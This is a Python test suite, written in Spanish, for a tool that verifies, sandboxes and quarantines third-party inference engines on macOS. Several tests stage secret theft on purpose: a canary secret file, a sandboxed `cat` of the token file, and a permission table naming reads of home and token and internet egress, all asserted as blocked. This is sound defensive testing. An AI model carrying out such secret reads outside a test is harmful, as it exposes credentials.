                                 "la firma no corresponde")
            self.assertEqual(verificar.call_args.kwargs, {"accion": "motor.instalar", "huella": huella})
            self.assertEqual(lanzadas, [])
            with mock.patch.object(firmas, "verificar", return_value=None):
                sal = mi.despachar(["activar", IDENT, "--json-stdin"], conforme)
        self.assertIsNone(sal["error"], sal)
        self.assertIsNone(sal["motores"][0]["confirmacion"], "una sola confirmación")
        self.assertEqual(lanzadas, [[REPO]])

        # La confirmación es de esos bytes: si la publicación cambia, vuelve a preguntar.
        otro = self.paquete(abierto="tcp")
        ficha = self.integrar(otro, probar=sin_tocar, confiado=False)
        self.assertEqual((ficha["estado"], ficha["causa"], g.confirmado(ficha)),
                         ("propuesto", "esperando tu confirmación", False))
        self.assertEqual(g.confirmados(g.leer()["motores"]), [], "una confirmación caducada no se reintenta")
        with mock.patch.object(mi, "_lanzar"), mock.patch.object(firmas, "verificar", return_value=None):
            mi.activar(IDENT, {"confirmacion": {"confirmado": True, "huella": ficha["huella"]}})
        ficha = self.integrar(otro, confiado=False)
        self.assertEqual((ficha["estado"], ficha["verificacion"]["tipo"]), ("integrado", "sha256 publicado por GitHub"))
        self.assertIn(IDENT, motores.registro())

    def test_el_catalogo_exige_la_suma_fijada_y_la_atestacion(self):
        activo = self.paquete()

        def sin_tocar(*a, **k):
            return self.fail("con el pin roto no se descarga")

        with parches_motores.parchear(motores, "_descargar", sin_tocar), \
                self.confiar({"digest": "sha256:" + "0" * 64}):
            ficha = self.integrar(activo, confiado=None)
        self.assertEqual(ficha["estado"], "no_compatible", ficha)
        self.assertIn("no coincide con el fijado", ficha["causa"])

        carpeta = tempfile.mkdtemp(dir=self.base)
        registro, gh = os.path.join(carpeta, "gh.log"), os.path.join(carpeta, "gh")
        for salida, estado in ((1, "no_compatible"), (0, "integrado")):
            with self.subTest(salida=salida):
                with open(gh, "w") as f:
                    f.write(f'#!/bin/sh\necho "$@" > "{registro}"\nexit {salida}\n')
                os.chmod(gh, 0o700)
                util.guardar_json(g.ARCHIVO, {})
                with mock.patch.dict(os.environ, {"PATH": carpeta + os.pathsep + os.environ["PATH"]}), \
                        self.confiar(activo, atestacion=True):
                    ficha = self.integrar(activo, confiado=None)
                self.assertEqual(ficha["estado"], estado, ficha)
                with open(registro) as f:
                    orden = f.read().split()
                self.assertEqual(orden[:2] + orden[-2:], ["attestation", "verify", "--repo", REPO])
        self.assertEqual(ficha["verificacion"]["tipo"], "catálogo de confianza y atestación de GitHub")
        publicas = [f for f in catalogo_motores.listar() if "confianza" in f]
        self.assertEqual(publicas, [])

    def test_pin_sin_atestacion_no_entra_en_confianza_ni_se_descarga(self):
        activo = self.paquete()
        with self.confiar(activo, atestacion=False):
            self.assertNotIn(REPO, g.confianza())
            ficha = self.integrar(activo, confiado=False)
        self.assertEqual(ficha["estado"], "propuesto", ficha)
        self.assertEqual(ficha["causa"], "esperando tu confirmación")
        self.assertFalse(motores.instalado(IDENT))

    def test_un_modelo_con_puerto_propio_no_recibe_un_motor_con_token(self):
        propio = {**self.modelo, "puerto": 8123, "servicio": "com.acme.mini"}
        util.guardar_json(rutas.OVERRIDES, {"mini": self.modelo, "propio": propio})
        util.guardar_json(rutas.CATALOGO, {"modelos": {"mini": self.modelo, "propio": propio}})
        self.integrar()
        over = util.leer_json(rutas.OVERRIDES)
        self.assertIn(IDENT, over["mini"]["motores"])
        self.assertEqual(over["propio"], propio)

    def test_un_proceso_ajeno_con_argumentos_no_utf8_no_rompe_la_instalacion(self):
        ajeno = subprocess.Popen(["/bin/sh", "-c", "sleep 30; :", b"\xe1-suelto"])
        self.addCleanup(ajeno.wait)
        self.addCleanup(ajeno.kill)
        self.assertIn("sleep 30", motores._listar_procesos())
        self.assertEqual(self.integrar()["estado"], "integrado")

    def test_si_no_pasa_queda_no_compatible_y_no_deja_nada(self):
        casos = {
            "la prueba falla": (dict(probar=lambda s, m: ("fallo", "no generó")), "no generó"),
            "el sha256 no coincide": (dict(activo={**self.paquete(), "digest": "sha256:" + "0" * 64}), "la huella no es la publicada"),
            "binario x86 con nombre arm64": (dict(activo=self.paquete(binario=b"\xcf\xfa\xed\xfe\x07\0\0\x01")),
                                             "Apple Silicon"),
            "instalador en vez de binario": (dict(activo=self.paquete(binario=b"#!/bin/sh\n")), "Apple Silicon"),
            "enlace que sale del paquete": (dict(activo=self.paquete(enlace_fuera=True)), "sale de él"),
        }
        for nombre, (cambios, causa) in casos.items():
            with self.subTest(nombre):
                util.guardar_json(g.ARCHIVO, {})
                ficha = self.integrar(**cambios)
                self.assertEqual(ficha["estado"], "no_compatible", ficha)
                self.assertIn(causa, ficha["causa"])
                self.assertEqual(self.en_disco(), [])
                self.assertNotIn(IDENT, motores.registro())
                self.assertEqual(util.leer_json(rutas.OVERRIDES)["mini"], self.modelo)

    def test_aplazada_o_sin_modelo_se_queda_propuesto(self):
        ficha = self.integrar(probar=lambda s, m: ("aplazada", "hay modelos respondiendo"))
        self.assertEqual((ficha["estado"], "respondiendo" in ficha["causa"]), ("propuesto", True))
        self.assertFalse(motores.instalado(IDENT))
        util.guardar_json(g.ARCHIVO, {})
        util.guardar_json(rutas.CATALOGO, {"modelos": {}})
        ficha = self.integrar(probar=lambda s, m: self.fail("sin modelo no se prueba"))
        self.assertEqual(ficha["estado"], "propuesto")
        self.assertIn("modelo compatible", ficha["causa"])

    def test_lo_que_se_descarga_para_probar_se_borra(self):
        readme = README.replace("./modelo.gguf", "acme/mini")

        def info_hf(repo):
            return {"sha": "b" * 40, "gated": False, "archivos": [{"tam": 2**30}]}

        util.guardar_json(rutas.CATALOGO, {"modelos": {}})
        carpeta = g._carpeta_hf("acme/mini")

        def descargar(repo, sha, patrones):
            ruta = os.path.join(carpeta, "snapshots", sha)
            os.makedirs(ruta)
            return ruta

        for resultado in (("fallo", "no arrancó"), ("ok", "responde")):
            with self.subTest(resultado[0]), mock.patch("gestor_modelos.hf.descargar", descargar):
                util.guardar_json(g.ARCHIVO, {})
                self.integrar(readme=readme, info_hf=info_hf, probar=lambda s, m: resultado)
                self.assertFalse(os.path.exists(carpeta))
        # Una versión nueva que también tiene que bajar el modelo y falla no degrada la ficha ni lo deja en disco.
        with mock.patch("gestor_modelos.hf.descargar", descargar):
            ficha = self.integrar(readme=readme, info_hf=info_hf, probar=lambda s, m: ("fallo", "no"), tag="v1.3.0")
        self.assertEqual((ficha["estado"], ficha["version"]), ("integrado", "1.2.0"))
        self.assertFalse(os.path.exists(carpeta))

    def test_una_ficha_no_pisa_un_motor_curado(self):
        self.integrar()
        ficha = g.leer()["motores"][IDENT]
        curado = motores.registro()["omlx"]
        util.guardar_json(g.ARCHIVO, {"motores": {
            "omlx": ficha, "gen-jundot-omlx": {**ficha, "descriptor": {**ficha["descriptor"], "repo": "jundot/omlx"}}}})
        self.assertEqual(motores.registro()["omlx"], curado)
        self.assertNotIn("gen-jundot-omlx", motores.registro())

    def test_pasada_automatica(self):
        novedad = {"repo": REPO, "categoria": "motor_texto", "licencia": "MIT", "estrellas": 900, "archivado": False}
        hechos = []
        with mock.patch.object(g, "integrar", lambda repo, **k: hechos.append(repo) or {}):
            g.integrar_pendientes(novedades_cache=[
                {**novedad, "repo": "a/cliente", "categoria": "cliente"},
                {**novedad, "repo": "a/gpl", "licencia": "GPL-3.0"},
                {**novedad, "repo": "jundot/omlx"}, *({**novedad, "repo": f"a/m{i}"} for i in range(5))])
            self.assertEqual(hechos, ["a/m0", "a/m1", "a/m2"])
            # El catálogo de confianza no necesita estar entre las novedades.
            hechos.clear()
            with self.confiar({"digest": "sha256:" + "a" * 64}):
                g.integrar_pendientes(novedades_cache=[])
            self.assertEqual(hechos, [REPO])
            self.assertFalse(mi.despachar(["automatica", "no", "--json"])["automatica"])
            hechos.clear()
            self.assertEqual(g.integrar_pendientes(novedades_cache=[novedad]), [])
            self.assertFalse(mi.quizas_integrar(True, lanzar=lambda *a, **k: self.fail("desactivada")))
            # Lo que la persona confirmó se termina aunque la búsqueda esté apagada.
            g.anotar(IDENT, "propuesto", repo=REPO, huella="a" * 64, autorizado="a" * 64)
            g.integrar_pendientes(novedades_cache=[{**novedad, "repo": "a/otro"}])
            self.assertEqual(hechos, [REPO])
        lanzadas = []

        def lanzar(orden, **k):
            return lanzadas.append(orden)

        self.assertTrue(mi.quizas_integrar(True, ahora=AHORA - 3 * mi.INTERVALO_S, lanzar=lanzar))
        os.unlink(g.ARCHIVO + ".pasada")
        mi.despachar(["automatica", "si", "--json"])
        self.assertFalse(mi.quizas_integrar(False, ahora=AHORA, lanzar=lanzar))
        self.assertTrue(mi.quizas_integrar(True, ahora=AHORA, lanzar=lanzar))
        self.assertFalse(mi.quizas_integrar(True, ahora=AHORA + 3600, lanzar=lanzar))
        self.assertEqual(lanzadas, [[sys.executable, "-P", "-B", "-m", "gestor_modelos.motores_integrados"]] * 2)
        os.unlink(g.ARCHIVO + ".pasada")
        self.assertEqual(mi.despachar(["retirar", "gen-no-existe", "--json"])["estado"], "error")
        self.assertEqual(mi.despachar(["borrar-todo", "--json"])["estado"], "error")

    # ── Adaptador real, en sandbox ──
    def servir(self, spec, esperar=True, forzar_infraccion=False):
        puerto = next(p for p in puertos_prueba.rango()
                      if all(_puerto_libre(p + desplazamiento, tipo)
                             for desplazamiento in (0, adaptador_generico.DESPLAZAMIENTO)
                             for tipo in (socket.SOCK_STREAM, socket.SOCK_DGRAM)))
        # En pruebas, las raíces de runtimes y modelos van por PID: el adaptador tiene que ver las de este proceso.
        raices = {n: getattr(rutas, n) for n in ("RUNTIMES_DEDICADOS", "NVME", "HF_HUB")}
        arranque = ("import os, sys; from gestor_modelos import rutas; vars(rutas).update(%r); "
                    "from gestor_modelos import adaptador_generico as a, alta; alta.publicar = lambda: None;\n"
                    "if os.environ.get('BRIDA_PRUEBA_INFRACCION'):\n"
                    "    infractores_originales = a.infractores; llamadas = [0]\n"
                    "    def simulada(familia, consultar=infractores_originales):\n"
                    "        llamadas[0] += 1\n"
                    "        if os.path.exists(os.environ.get('BRIDA_PRUEBA_LISTO', '/dev/null')) is False:\n"
                    "            return consultar(familia)\n"
                    "        if llamadas[0] >= int(os.environ['BRIDA_PRUEBA_INFRACCION']):\n"
                    "            return {familia.raiz: ['0.0.0.0:1']}\n"
                    "        return consultar(familia)\n"
                    "    a.infractores = simulada\n"
                    "if os.environ.get('BRIDA_PRUEBA_LISTO'):\n"
                    "    real_serve = a.puente_openai.ThreadingHTTPServer.serve_forever\n"
                    "    def serve_con_marca(servidor, *args, **kwargs):\n"
                    "        with open(os.environ['BRIDA_PRUEBA_LISTO'], 'w') as f: f.write('listo')\n"
                    "        return real_serve(servidor, *args, **kwargs)\n"
                    "    a.puente_openai.ThreadingHTTPServer.serve_forever = serve_con_marca\n"
                    "if os.environ.get('BRIDA_PRUEBA_MEDICION'):\n"
                    "    consultar = a.infractores\n"
                    "    def medida(familia, original=consultar):\n"
                    "        resultado = original(familia)\n"
                    "        if resultado:\n"
                    "            import time\n"
                    "            ruta = os.path.join(a.motores_genericos.datos_motor('gen-acme-motorfalso'), 'vigilante-detecta-ns')\n"
                    "            with open(ruta, 'w') as f: f.write(str(time.monotonic_ns()))\n"
                    "        return resultado\n"
                    "    a.infractores = medida\n"
                    "sys.exit(a.main(sys.argv[1:]))\n" % raices)
        # Un `osascript` falso recoge el aviso sin notificar nada en este Mac.
        falsos = os.path.join(self.base, "falsos")
        os.makedirs(falsos, exist_ok=True)
        with open(os.path.join(falsos, "osascript"), "w") as f:
            f.write(f'#!/bin/sh\nprintf "%s\\n" "$@" >> "{falsos}/avisos"\n')
        os.chmod(os.path.join(falsos, "osascript"), 0o700)
        orden = [sys.executable, "-c", arranque, "--puerto", str(puerto), "--motor", IDENT, "--id", "mini",
                 "--binario", spec["binario"], "--modelo", spec["ruta"]]
        marca_listo = os.path.join(self.base, f"listo-{puerto}")
        if os.path.exists(marca_listo):
            os.unlink(marca_listo)
        proceso = subprocess.Popen(
            orden, cwd=os.path.dirname(os.path.dirname(adaptador_generico.__file__)),
            env={**os.environ, "SECRETO_DEL_GESTOR": "no-debe-llegar",
                 **({"BRIDA_PRUEBA_INFRACCION": str(int(forzar_infraccion))} if forzar_infraccion else {}),
                 "BRIDA_PRUEBA_LISTO": marca_listo,
                 "BRIDA_PRUEBA_MEDICION": "1",
                 "PATH": falsos + os.pathsep + os.environ["PATH"]},
            stdout=subprocess.DEVNULL, stderr=subprocess.PIPE, text=True, start_new_session=True)

        def apagar():
            if proceso.poll() is None:
                os.killpg(proceso.pid, signal.SIGTERM)
                proceso.wait(timeout=20)
            if not proceso.stderr.closed:
                proceso.stderr.close()

        self.addCleanup(apagar)
        limite = time.monotonic() + 30
        while esperar and time.monotonic() < limite:
            try:
                solicitud = urllib.request.Request(f"http://127.0.0.1:{puerto}/health",
                                                   headers={"Authorization": f"Bearer {claves_motor.leer_token(puerto)}"})
                with urllib.request.urlopen(solicitud, timeout=2):
                    return puerto, proceso, apagar
            except (OSError, urllib.error.URLError):
                codigo = proceso.poll()
                if codigo is not None:
                    self.fail(f"el adaptador murió al arrancar (código {codigo}): {proceso.stderr.read()}")
                time.sleep(0.2)
        self.assertFalse(esperar, "el motor no contestó a tiempo")
        return puerto, proceso, apagar

    def instalado_en(self) -> dict:
        """La spec del motor ya integrado, como la usa el gestor."""
        return util.leer_json(rutas.OVERRIDES)["mini"]["motores"][IDENT]

    def pids_del_motor(self) -> list[int]:
        with open(os.path.join(g.datos_motor(IDENT), "pids")) as f:
            return [int(x) for x in f.read().split()]

    def test_el_adaptador_sirve_con_nuestro_id_y_el_binario_queda_encerrado(self):
        canario = os.path.join(rutas.H, "canario-secreto")
        with open(canario, "w") as f:
            f.write("clave")
        self.addCleanup(os.unlink, canario)
        with open(self.gguf + ".parte2", "wb") as f:
            f.write(b"GGUF")
        informes, tokens_publicos, sockets = [], [], []

        def probar(spec, modelo):
            puerto, proceso, apagar = self.servir(spec)
            tokens_publicos.append(claves_motor.leer_token(puerto))
            with urllib.request.urlopen(f"http://127.0.0.1:{puerto}/v1/models", timeout=5) as r:
                self.assertEqual([x["id"] for x in json.load(r)["data"]], ["mini"])
            peticion = urllib.request.Request(f"http://127.0.0.1:{puerto}/v1/chat/completions",
                                              json.dumps({"model": "mini", "messages": []}).encode(),
                                              {"Content-Type": "application/json",
                                               "Authorization": f"Bearer {tokens_publicos[-1]}"})
            with urllib.request.urlopen(peticion, timeout=10) as r:
                respuesta = json.load(r)
            self.assertEqual(respuesta["model"], "interno", "el campo model se traduce al del motor")
            informes.append(json.loads(respuesta["choices"][0]["message"]["content"]))
            familia = vigilancia_motor.Familia(
                proceso.pid, os.path.join(rutas.RUNTIMES_DEDICADOS, IDENT), g.datos_motor(IDENT))
            sockets.append(vigilancia_motor.infractores(familia))
            apagar()
            return "ok", "responde"

        self.assertEqual(self.integrar(probar=probar)["estado"], "integrado")
        visto = informes[0]
        self.assertNotIn(tokens_publicos[0], json.dumps(visto), "el token público no llega al motor ni a su entorno")
        self.assertEqual(visto["args"][:4], ["serve", "--model", self.gguf, "--host"])
        self.assertEqual(visto["args"][4], "127.0.0.1")
        permisos = {"salida_local": False, "salida_internet": False, "lee_casa": False, "lee_usuarios": False,
                    "escribe_casa": False, "escribe_datos": True, "lee_modelo": True, "lee_fragmento": True,
                    "senala_ajeno": False, "lee_temporal_ajeno": False, "lista_temporales": False,
                    "escribe_su_temporal": True, "lee_token": False}
        self.assertEqual({k: visto[k] for k in permisos}, permisos)
        self.assertEqual(visto["binds_denegados"],
                         {"0.0.0.0": False, "otro_puerto": True, "localhost": True, "udp": False})
        self.assertRegex(visto["autorizacion"], r"^Bearer .{32,}$", "el puente añade la autorización interna")
        self.assertEqual(sockets[0], {},
                         "el servidor activo fuerza 127.0.0.1 aunque Seatbelt no filtre por IP")
        self.assertNotIn("SECRETO_DEL_GESTOR", visto["entorno"])
        self.assertNotIn("GESTOR_PRUEBA", visto["entorno"])
        self.assertFalse(os.path.exists(os.path.join(rutas.H, "intruso")))

    def test_el_token_no_se_lee_aunque_su_carpeta_caiga_en_una_ruta_permitida(self):
        datos = g.datos_motor(IDENT)
        with mock.patch.object(rutas, "estado", lambda nombre: os.path.join(datos, "tmp", nombre)):
            claves_motor.guardar_token(1, "secreto-de-este-arranque")
            orden = adaptador_generico.perfil(datos, datos, datos, 20001)
            token = claves_motor.archivo_token(1)
        vecino = os.path.join(datos, "vecino")
        with open(vecino, "w") as f:
            f.write("legible")

        def leer(ruta):
            return subprocess.run([*orden, "/bin/cat", ruta], capture_output=True, text=True, timeout=30)

        self.assertEqual(leer(vecino).stdout, "legible", "la carpeta está permitida")
        self.assertNotIn("secreto", leer(token).stdout)
        self.assertNotEqual(leer(token).returncode, 0)

    def test_el_puente_exige_el_token_de_este_arranque(self):
        self.integrar()
        tokens, registros = [], []
        for _ in range(2):
            puerto, proceso, apagar = self.servir(self.instalado_en())
            archivo = claves_motor.archivo_token(puerto)
            self.assertEqual(os.path.commonpath([archivo, rutas.BRIDA_TMP]), rutas.BRIDA_TMP)
            self.assertEqual(os.stat(archivo).st_mode & 0o777, 0o600)
            token = claves_motor.leer_token(puerto)
            tokens.append(token)
            self.assertGreaterEqual(len(token), 32)

            def pedir(metodo, ruta, autorizacion=None):
                c = http.client.HTTPConnection("127.0.0.1", puerto, timeout=10)
                self.addCleanup(c.close)
                cabeceras = {"Content-Type": "application/json"}
                if autorizacion:
                    cabeceras["Authorization"] = autorizacion
                c.request(metodo, ruta, json.dumps({"messages": []}) if metodo == "POST" else None, cabeceras)
                return c.getresponse().status

            for ruta, metodo in (("/v1/models", "GET"), ("/v1/chat/completions", "POST"), ("/slots", "GET")):
                for autorizacion in (None, "Bearer local", f"Bearer {token}x", token):
                    with self.subTest(ruta=ruta, autorizacion=autorizacion and autorizacion[:12]):
                        self.assertEqual(pedir(metodo, ruta, autorizacion), 401)
                with self.subTest(ruta=ruta, autorizacion="buena"):
                    self.assertEqual(pedir(metodo, ruta, f"Bearer {token}"), 200)
            self.assertEqual(pedir("GET", "/health"), 401)
            self.assertEqual(pedir("GET", "/health", f"Bearer {token}"), 200)
            interno = puerto + adaptador_generico.DESPLAZAMIENTO
            conexion = http.client.HTTPConnection("127.0.0.1", interno, timeout=5)
            self.addCleanup(conexion.close)
            conexion.request("GET", "/v1/models")
            self.assertEqual(conexion.getresponse().status, 401,
                             "otro proceso local sin el token interno no usa el motor")
            self.assertNotIn(token, json.dumps(proceso.args), "el token público no se pasa como argumento al lanzador")
            os.killpg(proceso.pid, signal.SIGTERM)
            self.assertEqual(proceso.wait(timeout=20), 0, "apagarlo no es un fallo")
            registros.append(proceso.stderr.read())
            apagar()
            self.assertFalse(os.path.exists(archivo), "el token no sobrevive al motor")
        self.assertNotEqual(tokens[0], tokens[1])
        self.assertFalse(any(t in r for t in tokens for r in registros))

    def test_libproc_lee_pid_y_padre_sin_invocar_ps(self):
        tabla = tabla_procesos.procesos_bsd([os.getpid(), os.getppid(), -1])
        self.assertEqual(tabla[os.getpid()][0], os.getppid())
        self.assertIn(os.getppid(), tabla)
        self.assertEqual(vigilancia_motor.procesos()[os.getpid()], os.getppid())

    def test_apagar_el_grupo_no_es_un_fallo_aunque_el_motor_muera_antes(self):
        # El gestor para el grupo entero: el motor puede caer antes de que el adaptador atienda su propio SIGTERM.
        guion = ("import subprocess, time; from gestor_modelos import puente_openai\n"
                 "hijo = subprocess.Popen(['/bin/sleep', '30']); puente_openai.vigilar(hijo, 'motor')\n"
                 "print(hijo.pid, flush=True); time.sleep(30)")
        proceso = subprocess.Popen([sys.executable, "-c", guion], stdout=subprocess.PIPE, text=True,
                                   cwd=os.path.dirname(os.path.dirname(puente_openai.__file__)))
        self.addCleanup(proceso.stdout.close)
        self.addCleanup(proceso.kill)
        os.kill(int(proceso.stdout.readline()), signal.SIGTERM)
        time.sleep(0.1)
        proceso.send_signal(signal.SIGTERM)
        self.assertEqual(proceso.wait(timeout=20), 0)

    def test_sin_permisos_privados_no_se_guarda_el_token(self):
        real = os.fstat

        def abierto(d):
            return os.stat_result((0o100644, *real(d)[1:]))

        with mock.patch.object(os, "fstat", abierto), self.assertRaisesRegex(SystemExit, "otros lo lean"):
            claves_motor.guardar_token(1, "x" * 40)
        self.assertFalse(os.path.exists(claves_motor.archivo_token(1)))

    def test_el_vigilante_cuarentena_si_detecta_una_escucha_fuera(self):
        self.assertEqual(self.integrar()["estado"], "integrado")
        spec = self.instalado_en()
        _, proceso, _ = self.servir(spec, forzar_infraccion=4)
        self.assertEqual(proceso.wait(timeout=40), 3)
        self.assertIn("escucha fuera del bucle local", proceso.stderr.read())
        ficha = g.leer()["motores"][IDENT]
        self.assertEqual(ficha["estado"], "cuarentena", ficha)
        self.assertIn("escuchaba fuera del bucle local", ficha["causa"])
        self.assertEqual(util.leer_json(rutas.OVERRIDES)["mini"], self.modelo)
        self.assertNotIn(IDENT, motores.registro())
        _, otro, _ = self.servir(spec, esperar=False)
        self.assertEqual(otro.wait(timeout=30), 1)
        self.assertIn("cuarentena", otro.stderr.read())
        self.assertEqual(self.integrar(probar=lambda s, m: self.fail("en cuarentena"))["estado"], "cuarentena")

    def test_un_motor_no_loopback_se_cuarentena_antes_de_registrarlo(self):
        mediciones = self._integrar_escucha_no_loopback("tcp")
        self.assertLess(mediciones[0], 5000, f"latencia de lsof/libproc: {mediciones}")
        self.assertNotIn(IDENT, motores.registro())
        self.assertEqual(util.leer_json(rutas.OVERRIDES)["mini"], self.modelo)

    def test_un_socket_udp_no_loopback_tambien_se_cuarentena(self):
        mediciones = self._integrar_escucha_no_loopback("udp")
        self.assertLess(mediciones[0], 5000, f"latencia de lsof/libproc: {mediciones}")

    def _integrar_escucha_no_loopback(self, modo):
        mediciones = []

        def probar(spec, modelo):
            puerto, proceso, apagar = self.servir(spec, esperar=False)
            ruta_token = claves_motor.archivo_token(puerto)
            limite = time.monotonic() + 0.3
            while proceso.poll() is None and not os.path.isfile(ruta_token) and time.monotonic() < limite:
                time.sleep(0.01)
            token_publico = None
            if proceso.poll() is None and os.path.isfile(ruta_token):
                try:
                    token_publico = claves_motor.leer_token(puerto)
                except FileNotFoundError:
                    pass
            if proceso.poll() is None and token_publico:
                peticion = urllib.request.Request(
                    f"http://127.0.0.1:{puerto}/v1/chat/completions",
                    json.dumps({"model": "mini", "messages": []}).encode(),
                    {"Content-Type": "application/json",
                     "Authorization": f"Bearer {token_publico}"})
                try:
                    with urllib.request.urlopen(peticion, timeout=0.15) as respuesta:
                        self.fail(f"el puente respondió antes de verificar los sockets: {respuesta.status}")
                except urllib.error.HTTPError as e:
                    self.fail(f"el puente procesó la solicitud antes de verificar los sockets: {e.code}")
                except (OSError, urllib.error.URLError, TimeoutError):
                    pass
            codigo = proceso.wait(timeout=5)
            salida = proceso.stderr.read()
            self.assertFalse(os.path.exists(os.path.join(self.base, f"listo-{puerto}")),
                             "el puente público no debe empezar a servir antes de verificar los sockets")
            datos = g.datos_motor(IDENT)
            ruta_peticiones = os.path.join(datos, "peticiones")
            peticiones = ""
            if os.path.exists(ruta_peticiones):
                with open(ruta_peticiones, encoding="utf-8") as f:
                    peticiones = f.read()
            with open(os.path.join(datos, "escucha-desde-ns"), encoding="ascii") as f:
                inicio = int(f.read())
            marca = os.path.join(datos, "vigilante-detecta-ns")
            self.assertTrue(os.path.isfile(marca), "el vigilante debe detectar el socket wildcard")
            with open(marca, encoding="ascii") as f:
                fin = int(f.read())
            latencia_ms = (fin - inicio) / 1_000_000
            mediciones.append(latencia_ms)
            print(f"Vigilancia de escucha no local ({modo}): {latencia_ms:.1f} ms")
            self.assertEqual(codigo, 3, salida)
            self.assertIn("escucha fuera del bucle local", salida)
            self.assertNotIn("POST /v1/chat/completions", peticiones,
                             "el puente público no debe reenviar solicitudes antes de la verificación")
            self.assertFalse(os.path.exists(claves_motor.archivo_token(puerto)))
            apagar()
            return "fallo", "escucha fuera del bucle local; motor no disponible"

        ficha = self.integrar(self.paquete(abierto=modo), probar=probar)
        self.assertEqual(ficha["estado"], "cuarentena", ficha)
        self.assertNotIn(IDENT, motores.registro())
        self.assertEqual(util.leer_json(rutas.OVERRIDES)["mini"], self.modelo)
        return mediciones

    def test_ajuste_red_por_motor_por_defecto_y_cambio_desde_contrato(self):
        self.assertEqual(ajustes_motores.red_motor(IDENT), "loopback")
        self.integrar()
        contrato = mi.contrato()
        self.assertEqual(contrato["motores"][0]["red"], "loopback")
        contrato = mi.despachar(["red", IDENT, "lan", "--json"])
        self.assertEqual(contrato["motores"][0]["red"], "lan")
        self.assertEqual(ajustes_motores.red_motor(IDENT), "lan")
        error = mi.despachar(["red", IDENT, "wan", "--json"])
        self.assertEqual((error["estado"], error["error"]["codigo"]), ("error", "ajustes_motores"))

    def test_ajuste_red_corrupto_vuelve_a_loopback_y_se_puede_reparar(self):
        ruta = ajustes_motores.ruta_estado()
        os.makedirs(os.path.dirname(ruta), exist_ok=True)
        with open(ruta, "w", encoding="utf-8") as f:
            json.dump({"version_esquema": 1, "motores": {IDENT: ["dato corrupto"]}}, f)
        self.assertEqual(ajustes_motores.red_motor(IDENT), "loopback")
        self.assertEqual(ajustes_motores.guardar_red_motor(IDENT, "lan"), "lan")
        self.assertEqual(ajustes_motores.red_motor(IDENT), "lan")

    def test_la_verificacion_respeta_red_lan_y_registra_la_decision(self):
        self.integrar()
        ajustes_motores.guardar_red_motor(IDENT, "lan")
        spec = self.instalado_en()
        # Este binario simulado escucha solo en loopback: la sonda inyecta la observación de una escucha LAN para
        # comprobar el criterio del vigilante sin abrir un puerto externo en el equipo.
        with open(os.path.join(os.path.dirname(spec["binario"]), "abierto"), "w") as f:
            f.write("loopback")
        puerto, proceso, apagar = self.servir(spec, forzar_infraccion=1)
        with urllib.request.urlopen(f"http://127.0.0.1:{puerto}/health",
                                    timeout=5) as respuesta:
            self.assertEqual(respuesta.status, 200)
        args = urllib.request.Request(
            f"http://127.0.0.1:{puerto}/v1/chat/completions",
            json.dumps({"model": "mini", "messages": []}).encode(),
            {"Content-Type": "application/json",
             "Authorization": f"Bearer {claves_motor.leer_token(puerto)}"})
        with urllib.request.urlopen(args, timeout=5) as respuesta:
            datos = json.loads(json.load(respuesta)["choices"][0]["message"]["content"])
        self.assertEqual(datos["args"][datos["args"].index("--host") + 1], "0.0.0.0")
        if proceso.poll() is None:
            os.killpg(proceso.pid, signal.SIGTERM)
            self.assertEqual(proceso.wait(timeout=20), 0)
        salida = proceso.stderr.read()
        apagar()
        self.assertIn("red=lan", salida)
        self.assertIn("decisión", salida)
        self.assertEqual(g.leer()["motores"][IDENT]["estado"], "integrado")

    def test_apagar_un_arranque_no_toca_otro_del_mismo_motor_y_se_lleva_a_los_suyos(self):
        self.integrar(self.paquete(abierto="quieto"))
        _, primero, apagar = self.servir(self.instalado_en())
        motor, suelto = self.pids_del_motor()
        puerto, segundo, _ = self.servir(self.instalado_en())
        apagar()
        vivos = vigilancia_motor.procesos()
        self.assertNotIn(motor, vivos)
        self.assertNotIn(suelto, vivos, "el hijo desligado cae con el adaptador")
        otro_motor = self.pids_del_motor()[2]
        self.assertIn(otro_motor, vigilancia_motor.procesos())
        with urllib.request.urlopen(f"http://127.0.0.1:{puerto}/v1/models", timeout=5) as r:
            self.assertEqual(r.status, 200)

    def test_la_prueba_de_produccion_llega_al_binario_por_mcode_servidor(self):
        """Sin dobles entre `integrar` y el binario: `mcode-servidor --probar-spec`, adaptador, sandbox y medición. Solo
        se fija si hay alguien usando modelos en este Mac, que no es lo que se comprueba (la guardia de memoria sí actúa)."""
        # En pruebas la raíz de runtimes cuelga del PID (en producción es fija) y `exec` lo conserva: el envoltorio
        # enlaza la de este proceso en la del servidor antes de cederle el paso.
        envoltorio = os.path.join(self.base, "servidor")
        aislados = os.path.join(rutas.NVME_PRUEBAS, "aislados")
        with open(envoltorio, "w") as f:
            f.write(f'#!/bin/sh\nmkdir -p "{aislados}/$$"\nln -s "{rutas.RUNTIMES_DEDICADOS}" "{aislados}/$$/runtimes"\n'
                    f'echo $$ > "{envoltorio}.pid"\nexec "{motores_prueba.SERVIDOR}" "$@"\n')
        os.chmod(envoltorio, 0o700)
        with mock.patch.object(motores_prueba, "SERVIDOR", envoltorio), \
                mock.patch.object(motores_prueba, "nadie_trabajando", return_value=(True, "")):
            ficha = self.integrar(probar=g._probar_real)
        if os.path.exists(envoltorio + ".pid"):   # antes de omitir: la guardia puede aplazar con el servidor ya lanzado
            with open(envoltorio + ".pid") as f:
                self.addCleanup(shutil.rmtree, os.path.join(aislados, f.read().strip()), ignore_errors=True)
        if ficha["estado"] == "propuesto":
            self.skipTest(f"sonda aplazada en este Mac: {ficha['causa']}")
        self.assertEqual(ficha["estado"], "integrado", ficha)
        self.assertRegex(ficha["prueba"]["detalle"], r"generó 3 tokens a \d+ tok/s")


def _puerto_libre(puerto: int, tipo: int) -> bool:
    """Evita colisiones TCP/UDP tanto en el puerto público como en el interno del adaptador."""
    with socket.socket(socket.AF_INET, tipo) as s:
        if tipo == socket.SOCK_STREAM:
            return s.connect_ex(("127.0.0.1", puerto)) != 0
        try:
            s.bind(("127.0.0.1", puerto))
        except OSError:
            return False
    return True


if __name__ == "__main__":
    unittest.main()
